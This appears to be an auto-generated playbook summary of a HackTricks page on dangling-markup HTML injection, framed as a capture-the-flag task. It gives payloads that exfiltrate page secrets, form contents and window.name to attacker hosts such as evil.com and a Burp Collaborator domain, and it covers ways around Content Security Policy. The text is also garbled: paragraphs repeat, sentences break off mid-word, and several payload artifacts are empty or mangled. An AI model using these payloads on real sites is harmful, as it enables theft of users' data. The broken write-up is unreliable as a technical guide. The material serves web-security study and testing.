# Dangling Markup - HTML scriptless injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-60FBBD10565D79A6`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/dangling-markup-html-scriptless-injection/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/dangling-markup-html-scriptless-injection/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

This technique can be use to extract information from a user when an HTML injection is found. This is very useful if you don't find any way to exploit a XSS but you can inject some HTML tags.\ It is also useful if some secret is saved in clear text in the HTML and you want to exfiltrate it from the client, or if you want to mislead some script execution. Several techniques commented here can be used to bypass some Content Security Policy by exfiltrating information in unexpected ways (html tags, CSS, http-meta tags, forms, base...).

## Concept

This technique can be use to extract information from a user when an HTML injection is found. This is very useful if you don't find any way to exploit a XSS but you can inject some HTML tags.\ It is also useful if some secret is saved in clear text in the HTML and you want to exfiltrate it from the client, or if you want to mislead some script execution. Several techniques commented here can be used to bypass some Content Security Policy by exfiltrating information in unexpected ways (html tags, CSS, http-meta tags, forms, base...).

## Objective

Reproduce the documented solution for Dangling Markup - HTML scriptless injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Stealing clear text secrets
- Stealing clear text secrets (command 2)
- Stealing clear text secrets (command 3)
- Stealing forms

## Phases

### analysis: Stealing clear text secrets

If you inject <img src='http://evil.com/log.cgi? when the page is loaded the victim will send you all the code between the injected img tag and the next quote inside the code. If a secret is somehow located in that chunk, you will steal i t(you can do the same thing using a double quote,take a look which could be more interesting to use). If the img tag is forbidden (due to CSP for example) you can also use <meta http-equiv="refresh" content="4; URL='http://evil.com/log.cgi? Note that Chrome blo

Documented artifact:
<img src='http://attacker.com/log.php?HTML=
<meta http-equiv="refresh" content='0; url=http://evil.com/log.php?text=
<meta http-equiv="refresh" content='0;URL=ftp://evil.com?a=

### analysis: Stealing clear text secrets (command 2)

If you inject @import//hackvertor.co.uk?     steal me!;

### analysis: Stealing clear text secrets (command 3)

If you inject <img src='http://evil.com/log.cgi? when the page is loaded the victim will send you all the code between the injected img tag and the next quote inside the code. If a secret is somehow located in that chunk, you will steal i t(you can do the same thing using a double quote,take a look which could be more interesting to use). If the img tag is forbidden (due to CSP for example) you can also use <meta http-equiv="refresh" content="4; URL='http://evil.com/log.cgi? Note that Chrome blo

Documented artifact:
<table background='//your-collaborator-id.burpcollaborator.net?'

### analysis: Stealing forms

Then, the forms that send data to path (like ) will send the data to the malicious domain.

Documented artifact:

### analysis: Stealing forms 3

The button can change the URL where the information of the form is going to be sent with the attribute "formaction": An attacker can use this to steal the information. Find an example of this attack in this writeup.

Documented artifact:
I get consumed!

### analysis: Stealing clear text secrets 2

Using the latest mentioned technique to steal forms (injecting a new form header) you can then inject a new input field: and this input field will contain all the content between its double quote and the next double quote in the HTML. This attack mix the "_Stealing clear text secrets_" with "_Stealing forms2_". You can do the same thing injecting a form and an tag. All the data until a closed is found will be sent:

Documented artifact:
<input type='hidden' name='review_body' value="

### analysis: Stealing clear text secrets 2 (command 2)

Using the latest mentioned technique to steal forms (injecting a new form header) you can then inject a new input field: and this input field will contain all the content between its double quote and the next double quote in the HTML. This attack mix the "_Stealing clear text secrets_" with "_Stealing forms2_". You can do the same thing injecting a form and an tag. All the data until a closed is found will be sent:

Documented artifact:
Click Me<option

### exploitation: Form parameter injection

You can change the path of a form and insert new values so an unexpected action will be performed:

Documented artifact:

                                        ← Injected lines

                        ← Existing form (ignored by the parser)
...
             ← Subverted field
...

...

### analysis: Stealing clear text secrets via noscript

Is a tag whose content will be interpreted if the browser doesn't support javascript (you can enable/disable Javascript in Chrome in chrome://settings/content/javascript). A way to exfiltrate the content of the web page from the point of injection to the bottom to an attacker controlled site will be injecting this:

Documented artifact:

### exploitation: Bypassing CSP with user interaction

From this portswiggers research you can learn that even from the most CSP restricted environments you can still exfiltrate data with some user interaction. In this occasion we are going to use the payload: Note that you will ask the victim to click on a link that will redirect him to payload controlled by you. Also note that the target attribute inside the base tag will contain HTML content until the next single quote.\ This will make that the value of window.name if the link is clicked is going

Documented artifact:
You must click me
<base target='

### exploitation: Bypassing CSP with user interaction (command 2)

From this portswiggers research you can learn that even from the most CSP restricted environments you can still exfiltrate data with some user interaction. In this occasion we are going to use the payload: Note that you will ask the victim to click on a link that will redirect him to payload controlled by you. Also note that the target attribute inside the base tag will contain HTML content until the next single quote.\ This will make that the value of window.name if the link is clicked is going

Documented artifact:

if(window.name) {
    new Image().src='//your-collaborator-id.burpcollaborator.net?'+encodeURIComponent(window.name);

### exploitation: Misleading script workflow 1 - HTML namespace attack

Insert a new tag with and id inside the HTML that will overwrite the next one and with a value that will affect the flow of a script. In this example you are selecting with whom a information is going to be shared:

Documented artifact:
     ← Injected markup
...
Share this status update with:                              ← Legitimate optional element of a dialog

...

function submit_status_update() {
  ...
  request.share_with = document.getElementById('share_with').value;
  ...
}

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/dangling-markup-html-scriptless-injection/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/dangling-markup-html-scriptless-injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
